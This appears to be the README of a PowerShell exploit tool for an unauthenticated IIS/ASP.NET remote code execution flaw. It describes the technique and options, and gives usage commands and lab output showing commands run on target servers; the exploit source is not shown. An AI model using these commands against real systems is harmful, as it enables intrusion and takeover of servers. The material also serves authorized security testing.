# NemesIIS - CVE-2026-142748 Exploit (PowerShell)

Single-file PowerShell port of the **NemesIIS** unauthenticated remote code
execution exploit for Microsoft IIS + classic ASP.NET (.NET Framework).

> **Authorized testing only.** Do not run this against systems you do not own
> or do not have written permission to test. You are responsible for your own
> use of this tool.

## About the vulnerability

NemesIIS (CVE-2026-142748) is a critical (CVSS 9.8) unauthenticated remote code
execution vulnerability in classic ASP.NET on .NET Framework, patched in the
Microsoft December 2026 updates and added to the CISA Known Exploited
Vulnerabilities (KEV) catalog.

The bug abuses the ASP.NET dynamic-compilation pipeline to compile
attacker-controlled VB.NET smuggled through the URL path, executing code as the
IIS application pool identity. ASP.NET Core is **not** affected.

This script reproduces the wire format byte-for-byte, executes a command, and
returns stdout/stderr.

## Features

- Executes commands and returns stdout/stderr (default: `whoami /all`)
- Three techniques: `universal`, `page`, `page-cookieless`
- 55 built-in WinSxS payloads, plus an optional local `winsxs.txt`
- Automatic temp-directory fallback for locked-down app pools
- HTTP proxy support, including HTTPS via CONNECT
- Optional TLS certificate verification
- Console output decoding for common code pages
- Auto-caches the first working WinSxS entry to `.nemesiis-cache`

## Tested on

Confirmed working in a VMware lab (IIS + classic ASP.NET, unpatched for this
CVE) against the following:

| Windows Server | Edition | Result |
| --- | --- | --- |
| 2016 | Datacenter Evaluation | RCE confirmed |
| 2019 | Datacenter Evaluation | RCE confirmed |
| 2022 | Datacenter Evaluation | RCE confirmed |
| 2025 | Standard Evaluation | RCE confirmed |

Sample run:

```text
[*] target  : http://192.168.204.132
[*] command : systeminfo | findstr /B /C:"OS Name"
[*] temp dirs: %TEMP%, C:\Windows\Temp, C:\inetpub\temp, C:\inetpub\temp\appPools, C:\Users\Public, C:\ProgramData
OS Name:                       Microsoft Windows Server 2025 Standard Evaluation
```

## Requirements

- Windows PowerShell 5.1 (no external dependencies)
- A target running IIS with ASP.NET on .NET Framework that is vulnerable

## Usage

```powershell
# Run a command
.\NemesIIS.ps1 -Target http://192.168.204.132 -Cmd "whoami"

# Default command is: whoami /all
.\NemesIIS.ps1 -Target http://192.168.204.132

# Against a custom .aspx page
.\NemesIIS.ps1 -Target http://192.168.204.132 -Technique page-cookieless -Page /test.aspx -Cmd "whoami"

# Through a proxy
.\NemesIIS.ps1 -Target https://10.0.0.5 -Cmd "ipconfig" -Proxy 127.0.0.1:8080
```

## Options

| Parameter | Default | Description |
| --- | --- | --- |
| `-Target` | *(required)* | Target URL, e.g. `http://host[:port]` |
| `-Cmd` | `whoami /all` | Command to execute |
| `-Technique` | `universal` | `universal`, `page`, or `page-cookieless` |
| `-Page` | | `.aspx` page path for the page techniques |
| `-Winsxs` | | Custom WinSxS candidate(s) |
| `-WinsxsFile` | | File with WinSxS candidates (default: `winsxs.txt`) |
| `-BasePath` | `/` | Application virtual directory |
| `-Dots` | `8` | `...` traversal depth for `universal` |
| `-MaxSegment` | `260` | Max injected segment length |
| `-TimeoutSec` | `15` | Connect/read timeout in seconds |
| `-Proxy` | | Proxy as `host:port` |
| `-VerifyTls` | off | Validate TLS certificates |
| `-ReadRetries` | `3` | Read-back attempts |
| `-ReadDelay` | `0.5` | Delay between read retries (seconds) |
| `-TmpDir` | | Force a specific temp dir for output files |
| `-StopOnFirst` | off | Stop after the first candidate |
| `-Nonce` | | Override the injection nonce |

## Sample run

![NemesIIS demo](nemesiis-demo.png)

## Techniques

- **`universal`** (default) - abuses the built-in
  `aspnet_webadmin\default.aspx` page shipped in WinSxS, so no custom page is
  needed. Tries all 55 candidates in order.
- **`page`** - VulnCheck-style; requires an existing `.aspx` page that compiles
  as VB (`-Page`).
- **`page-cookieless`** - like `page`, but bypasses the ~260 character URL
  length limit; generally more reliable for longer payloads.

## Command notes

- Commands run through `cmd.exe /c`. For anything complex, PowerShell, or
  non-ASCII, use:
  `powershell -NoProfile -EncodedCommand <base64>`.
- Non-ASCII characters in a command are mangled because the request is sent as
  ASCII. Base64 avoids this.
- Avoid blocking commands such as `ping -t`, `pause`, or `timeout` - the
  exploit waits for the process to exit.

## References

- [MSRC - CVE-2026-142748](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-142748)
- [CISA Known Exploited Vulnerabilities Catalog](https://www.cisa.gov/known-exploited-vulnerabilities-catalog)

## Disclaimer

This tool is provided for authorized security testing and research only. The author is not responsible for any misuse or damage caused by this tool.
